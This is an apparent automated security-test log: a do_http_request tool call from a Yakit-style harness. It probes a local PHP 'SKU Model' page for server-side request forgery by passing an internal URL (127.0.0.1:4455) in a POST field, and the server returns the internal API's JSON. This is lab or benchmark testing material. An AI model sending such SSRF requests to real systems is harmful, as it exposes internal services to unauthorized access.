# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-7
- **Identifier**: ssrf_internal_api_other_endpoi
- **Call ID**: 3EyerFd0vjAghngsiPc82zw6G1S

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=http://127.0.0.1:4455/sku_validation
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (300 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 50
Content-Type: application/x-www-form-urlencoded

url=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_validation
[info] remote 127.0.0.1:8081 is open
[info] dns: 520ns, connect: 438.288µs, server: 40.074329ms, total: 41.613298ms
[info] response: HTTP/1.1 200 OK (body size: 692)
[info] request packet [size:300] saved to /home/djx/yakit-projects/temp/http-request-1188602944.txt
[info] response packet [size:890] saved to /home/djx/yakit-projects/temp/http-response-2176461085.txt
[info] response packet (890 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 05:23:54 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 692

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku_validation" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            {"status":"success","data":[{"sku":"VAL123","valid":false},{"sku":"VAL456","valid":false},{"sku":"VAL789","valid":false}]}
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
